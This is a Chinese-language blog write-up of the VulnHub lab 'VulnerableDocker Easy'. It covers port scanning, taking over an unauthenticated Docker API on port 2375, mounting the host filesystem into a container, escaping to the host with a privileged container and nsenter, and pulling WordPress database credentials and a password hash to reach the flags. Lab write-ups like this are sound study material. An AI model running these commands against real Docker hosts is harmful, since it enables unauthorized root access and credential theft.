+++
date = '2026-12-11T19:54:33+08:00'
draft = false
title = '[VulnHub靶机]VulnerableDocker Easy渗透记录'
tags = ['渗透','Vulnhub','Docker']
categories = ["靶机渗透"]
+++

目标:

1. 获得flag1和flag3(没有flag2, 靶机的作者忘放了)
2. 获得宿主机root权限

## 主机发现&端口扫描

攻击机IP: 10.10.10.3  
靶机IP: 10.10.10.34

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Easy]
└─$ sudo arp-scan -l
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 10.10.10.3
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.10.10.1      00:50:56:c0:00:08       VMware, Inc.
10.10.10.2      00:50:56:fc:41:2a       VMware, Inc.
10.10.10.34     00:0c:29:68:39:e4       VMware, Inc.
10.10.10.254    00:50:56:fd:fc:85       VMware, Inc.

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 1.964 seconds (130.35 hosts/sec). 4 responded
```

探测开放端口

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Easy]
└─$ nmap -sT --min-rate 10000 -p- 10.10.10.34
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-11 19:57 +0800
Nmap scan report for 10.10.10.34
Host is up (0.00040s latency).
Not shown: 65532 closed tcp ports (conn-refused)
PORT     STATE SERVICE
22/tcp   open  ssh
2375/tcp open  docker
8000/tcp open  http-alt
MAC Address: 00:0C:29:68:39:E4 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 1.96 seconds
```

详细扫描

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Easy]                                                                                                                                                           19:58 [42/70]
└─$ nmap -sT -sV -sC -O -p22,2375,8000,1 10.10.10.34                                                                                                                                                             
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-11 19:58 +0800
WARNING: Service 10.10.10.34:2375 had already soft-matched http, but now soft-matched docker; ignoring second value
WARNING: Service 10.10.10.34:2375 had already soft-matched http, but now soft-matched docker; ignoring second value
Nmap scan report for 10.10.10.34
Host is up (0.00040s latency).

PORT     STATE  SERVICE VERSION
1/tcp    closed tcpmux
22/tcp   open   ssh     OpenSSH 6.6p1 Ubuntu 2ubuntu1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   1024 45:13:08:81:70:6d:46:c3:50:ed:3c:ab:ae:d6:e1:85 (DSA)
|   2048 4c:e7:2b:01:52:16:1d:5c:6b:09:9d:3d:4b:bb:79:90 (RSA)
|   256 cc:2f:62:71:4c:ea:6c:a6:d8:a7:4f:eb:82:2a:22:ba (ECDSA)
|_  256 73:bf:b4:d6:ad:51:e3:99:26:29:b7:42:e3:ff:c3:81 (ED25519)
2375/tcp open   docker  Docker 17.06.0-ce
|_http-title: Site doesn't have a title (application/json).
| fingerprint-strings:
|   FourOhFourRequest:
|     HTTP/1.0 404 Not Found
|     Content-Type: application/json
|     Date: Fri, 11 Dec 2026 11:58:36 GMT
|     Content-Length: 29
|     {"message":"page not found"}
|   GenericLines, Help, LPDString, RTSPRequest, SIPOptions, SSLSessionReq, Socks5:
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   GetRequest:
|     HTTP/1.0 404 Not Found
|     Content-Type: application/json
|     Date: Fri, 11 Dec 2026 11:58:21 GMT
|     Content-Length: 29
|     {"message":"page not found"}
|   HTTPOptions:
|     HTTP/1.0 200 OK
|     Api-Version: 1.30
|     Docker-Experimental: false
|     Ostype: linux
|     Server: Docker/17.06.0-ce (linux)
|     Date: Fri, 11 Dec 2026 11:58:21 GMT
|     Content-Length: 0
|     Content-Type: text/plain; charset=utf-8
|   docker:                                         
|     HTTP/1.1 400 Bad Request: missing required Host header
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|_    Request: missing required Host header         
| docker-version:                        
|   Version: 17.06.0-ce
|   MinAPIVersion: 1.12                                                            
|   KernelVersion: 3.13.0-128-generic
|   Arch: amd64                                                                    
|   BuildTime: 2017-06-23T21:17:13.228983331+00:00
|   GitCommit: 02c1d87                              
|   ApiVersion: 1.30                                
|   Os: linux                                       
|_  GoVersion: go1.8.3                              
8000/tcp open   http    Apache httpd 2.4.10 ((Debian))                                                  
|_http-generator: WordPress 4.8.1                   
|_http-server-header: Apache/2.4.10 (Debian)
| http-robots.txt: 1 disallowed entry               
|_/wp-admin/                                        
|_http-open-proxy: Proxy might be redirecting requests                                                  
|_http-title: NotSoEasy Docker &#8211; Just another WordPress site                                      
MAC Address: 00:0C:29:68:39:E4 (VMware)             
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:                                 
OS:SCAN(V=7.991%E=4%D=12/11%OT=22%CT=1%CU=44129%PV=Y%DS=1%DC=D%G=Y%M=000C29                             
OS:%TM=6B1BE57E%P=x86_64-pc-linux-gnu)SEQ(SP=100%GCD=1%ISR=109%TI=Z%CI=I%TS                             
OS:=8)SEQ(SP=102%GCD=1%ISR=109%TI=Z%CI=I%TS=8)SEQ(SP=104%GCD=1%ISR=10B%TI=Z                             
OS:%CI=I%II=I%TS=8)SEQ(SP=105%GCD=1%ISR=10C%TI=Z%CI=I%TS=8)SEQ(SP=108%GCD=1                             
OS:%ISR=10E%TI=Z%CI=I%TS=8)OPS(O1=M5B4ST11NW7%O2=M5B4ST11NW7%O3=M5B4NNT11NW                             
OS:7%O4=M5B4ST11NW7%O5=M5B4ST11NW7%O6=M5B4ST11)WIN(W1=7120%W2=7120%W3=7120%                             
OS:W4=7120%W5=7120%W6=7120)ECN(R=Y%DF=Y%T=40%W=7210%O=M5B4NNSNW7%CC=Y%Q=)T1                             
OS:(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%                             
OS:S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B                             
OS:1C2A1A3%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T7(R=Y%DF=                             
OS:Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1C2A1A3%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0                             
OS:%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=N)IE(R=Y%DFI=N%T=40%CD=S)                                    

Network Distance: 1 hop                             
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel                                                 

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 39.97 seconds
```

漏洞扫描, 发现8000端口运行的是WordPress 4.8.35, 并且得到了一个用户名`bob`

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Easy]
└─$ nmap --script=vuln -p22,2375,8000 10.10.10.34
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-11 20:02 +0800
Nmap scan report for 10.10.10.34
Host is up (0.00036s latency).

PORT     STATE SERVICE
22/tcp   open  ssh
2375/tcp open  docker
8000/tcp open  http-alt
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-aspnet-debug:
|_  status: DEBUG is enabled
| http-wordpress-users:
| Username found: bob
|_Search stopped at ID #25. Increase the upper limit if necessary with 'http-wordpress-users.limit'
|_http-csrf: Couldn't find any CSRF vulnerabilities.
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-sql-injection: ERROR: Script execution failed (use -d to debug)
| http-enum:
|   /blog/: Blog
|   /wp-login.php: Possible admin folder
|   /wp-json: Possible admin folder
|   /atom/: RSS or Atom feed
|   /rss/: RSS or Atom feed
|   /robots.txt: Robots file
|   /readme.html: Wordpress version: 2
|   /: WordPress version: 4.8.35
|   ?feed=rss2: Wordpress version: 4.8.35
|   /feed: Wordpress version: 4.8.35
|   /feed/: Wordpress version: 4.8.35
|   /feed/rss2: Wordpress version: 4.8.35
|   /wp-includes/images/rss.png: Wordpress version 2.2 found.
|   /wp-includes/js/jquery/suggest.js: Wordpress version 2.5 found.
|   /wp-includes/images/blank.gif: Wordpress version 2.6 found.
|   /wp-includes/js/comment-reply.js: Wordpress version 2.7 found.
|   /wp-login.php: Wordpress login page.
|   /wp-admin/upgrade.php: Wordpress login page.
|   /readme.html: Interesting, a readme.
|   /0/: Potentially interesting folder
|   /contact/: Potentially interesting folder
|_  /home/: Potentially interesting folder
MAC Address: 00:0C:29:68:39:E4 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 174.04 seconds
```

## Docker渗透

### 2375端口利用

> Docker 的 2375 端口是未加密的 REST API 端点，专用于远程连接守护进程，官方默认并不开启。一旦该端口在无认证的情况下暴露，攻击者可以直接利用 API 执行命令

远程连接并列出靶机所有镜像

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Easy]
└─$ docker -H tcp://10.10.10.34:2375 images
REPOSITORY                 TAG       IMAGE ID       CREATED       SIZE
wordpress                  latest    c4260b289fc7   9 years ago   406MB
mysql                      5.7       c73c7527c03a   9 years ago   412MB
jeroenpeeters/docker-ssh   latest    7d3ecb48134e   9 years ago   43.2MB
```

查看正在运行的容器

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Easy]
└─$ docker -H tcp://10.10.10.34:2375 ps    
CONTAINER ID   IMAGE                      COMMAND                   CREATED       STATUS                  PORTS                  NAMES
8f4bca8ef241   wordpress:latest           "docker-entrypoint.s…"   9 years ago   Up Less than a second   0.0.0.0:8000->80/tcp   content_wordpress_1
13f0a3bb2706   mysql:5.7                  "docker-entrypoint.s…"   9 years ago   Up Less than a second   3306/tcp               content_db_1
b90babce1037   jeroenpeeters/docker-ssh   "npm start"               9 years ago   Up Less than a second   22/tcp, 8022/tcp       content_ssh_1
```

进入容器wordpress容器

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Easy]
└─$ docker -H tcp://10.10.10.34:2375 exec -it content_wordpress_1 /bin/bash
root@8f4bca8ef241:/var/www/html# whoami
root
```

找了半天没有发现flag  
使用run创建一个新容器并使用-v将宿主机根目录挂载到这个新容器中, 这样我们就能读写宿主机的文件了

```shell
docker -H tcp://10.10.10.34:2375 run --rm -it -v /:/mnt wordpress /bin/bash
```

切换到容器内的/mnt目录, 确认能访问宿主机文件系统, 并且发现了flag_3文件

```shell
root@ebb3e7f0c115:/var/www/html# cd /mnt
root@ebb3e7f0c115:/mnt# ls -lah
total 88K
drwxr-xr-x  22 root root 4.0K Aug 22  2017 .
drwxr-xr-x  69 root root 4.0K Dec 11 13:03 ..
drwxr-xr-x   2 root root 4.0K Aug 16  2017 bin
drwxr-xr-x   3 root root 4.0K Aug 22  2017 boot
drwxr-xr-x  15 root root 4.1K Dec 11  2026 dev
drwxr-xr-x  90 root root 4.0K Dec 11  2026 etc
-r--------   1 root root  414 Aug 21  2017 flag_3
drwxr-xr-x   4 root root 4.0K Aug 16  2017 home
lrwxrwxrwx   1 root root   34 Aug 16  2017 initrd.img -> boot/initrd.img-3.13.0-128-generic
drwxr-xr-x  21 root root 4.0K Aug 16  2017 lib
drwxr-xr-x   2 root root 4.0K Aug 16  2017 lib64
drwx------   2 root root  16K Aug 14  2017 lost+found
drwxr-xr-x   3 root root 4.0K Aug 14  2017 media
drwxr-xr-x   2 root root 4.0K Apr 10  2014 mnt
drwxr-xr-x   2 root root 4.0K Apr 16  2014 opt
dr-xr-xr-x 145 root root    0 Dec 11  2026 proc
drwx------   4 root root 4.0K Aug 22  2017 root
drwxr-xr-x  19 root root  700 Dec 11  2026 run
drwxr-xr-x   2 root root 4.0K Aug 16  2017 sbin
drwxr-xr-x   2 root root 4.0K Apr 16  2014 srv
dr-xr-xr-x  13 root root    0 Dec 11  2026 sys
drwxrwxrwt   2 root root 4.0K Dec 11 13:03 tmp
drwxr-xr-x  10 root root 4.0K Aug 14  2017 usr
drwxr-xr-x  12 root root 4.0K Aug 14  2017 var
lrwxrwxrwx   1 root root   31 Aug 16  2017 vmlinuz -> boot/vmlinuz-3.13.0-128-generic
```

读取flag_3

```text
d867a73c70770e73b65e6949dd074285dfdee80a8db333a7528390f6

Awesome so you reached host

Well done

Now the bigger challenge try to understand and fix the bugs.

If you want more attack targets look at the shadow file and try cracking passwords :P

Thanks for playing the challenges we hope you enjoyed all levels

You can send your suggestions bricks bats criticism or appreciations 
on vulndocker@notsosecure.com
```

### 容器逃逸

虽然我们已经拿到了宿主机的文件系统, 但我们还没有宿主机的shell, 我们创建具有宿主机 PID Namespace 和高权限的容器，然后使用 nsenter 进入宿主机的运行环境

```shell
docker -H tcp://10.10.10.34:2375 run --rm -it --privileged --pid=host --network=host --ipc=host --uts=host -v /:/hostOS /bin/bash

root@vulndocker:/# nsenter -t 1 -m -u -i -n -p -r -w /bin/bash
```

做个实验, 用nc监听6767端口, 再使用nmap从攻击机扫描, 发现确实开启了, 说明我们成功逃逸到了宿主机环境

```shell
root@vulndocker:/# nc -lvnp 6767
Listening on [0.0.0.0] (family 0, port 6767)

┌──(kali㉿kali)-[~/VulnerableDocker-Easy]
└─$ nmap -Pn -sS -p6767 10.10.10.34
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-12 21:19 +0800
Nmap scan report for 10.10.10.34
Host is up (0.00033s latency).

PORT     STATE SERVICE
6767/tcp open  bmc-perf-agent
MAC Address: 00:0C:29:68:39:E4 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 0.68 seconds
```

## WordPress渗透

flag1还没有发现, 有可能藏在wordpress中, 我们进入wordpress容器并提取数据库密码

```shell
docker -H tcp://10.10.10.34:2375 exec -it content_wordpress_1 /bin/bash
root@8f4bca8ef241:/var/www/html# ls
index.php    wp-activate.php     wp-comments-post.php  wp-content   wp-links-opml.php  wp-mail.php      wp-trackback.php
license.txt  wp-admin            wp-config-sample.php  wp-cron.php  wp-load.php        wp-settings.php  xmlrpc.php
readme.html  wp-blog-header.php  wp-config.php         wp-includes  wp-login.php       wp-signup.php
root@8f4bca8ef241:/var/www/html# grep DB wp-config.php
define('DB_NAME', 'wordpress');
define('DB_USER', 'wordpress');
define('DB_PASSWORD', 'WordPressISBest');
define('DB_HOST', 'db:3306');
define('DB_CHARSET', 'utf8');
define('DB_COLLATE', '');
```

得到数据库用户名: `wordpress`, 密码: `WordPressISBest`  
进入数据库容器并登录数据库

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Easy]
└─$ docker -H tcp://10.10.10.34:2375 exec -it content_db_1 /bin/bash       
root@13f0a3bb2706:/# mysql -uwordpress -pWordPressISBest
mysql: [Warning] Using a password on the command line interface can be insecure.
Welcome to the MySQL monitor.  Commands end with ; or \g.
Your MySQL connection id is 4
Server version: 5.7.19 MySQL Community Server (GPL)

Copyright (c) 2000, 2017, Oracle and/or its affiliates. All rights reserved.

Oracle is a registered trademark of Oracle Corporation and/or its
affiliates. Other names may be trademarks of their respective
owners.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

mysql>
```

提取bob密码哈希

```sql
mysql> USE wordpress;show tables;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
+-----------------------+
| Tables_in_wordpress   |
+-----------------------+
| wp_commentmeta        |
| wp_comments           |
| wp_links              |
| wp_options            |
| wp_postmeta           |
| wp_posts              |
| wp_term_relationships |
| wp_term_taxonomy      |
| wp_termmeta           |
| wp_terms              |
| wp_usermeta           |
| wp_users              |
+-----------------------+
12 rows in set (0.00 sec)

mysql> SELECT user_login,user_pass FROM wp_users;
+------------+------------------------------------+
| user_login | user_pass                          |
+------------+------------------------------------+
| bob        | $P$B0VtNkHE4cR4TTnEMypX1XyR3tu3z1. |
+------------+------------------------------------+
1 row in set (0.01 sec)
```

通过使用在线工具查询, 得知明文密码为`Welcome1`

现在使用用户名`bob`, 密码`Welcome1`登录WordPress

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/VulnerableDocker-Easy/%E7%99%BB%E5%BD%95bob.png)

在Drafts板块发现flag1

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/VulnerableDocker-Easy/Drafts.png)

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/VulnerableDocker-Easy/flag1.png)

至此我们收集到了所有的flag并获得了宿主机root权限, 本靶机Easy难度完成
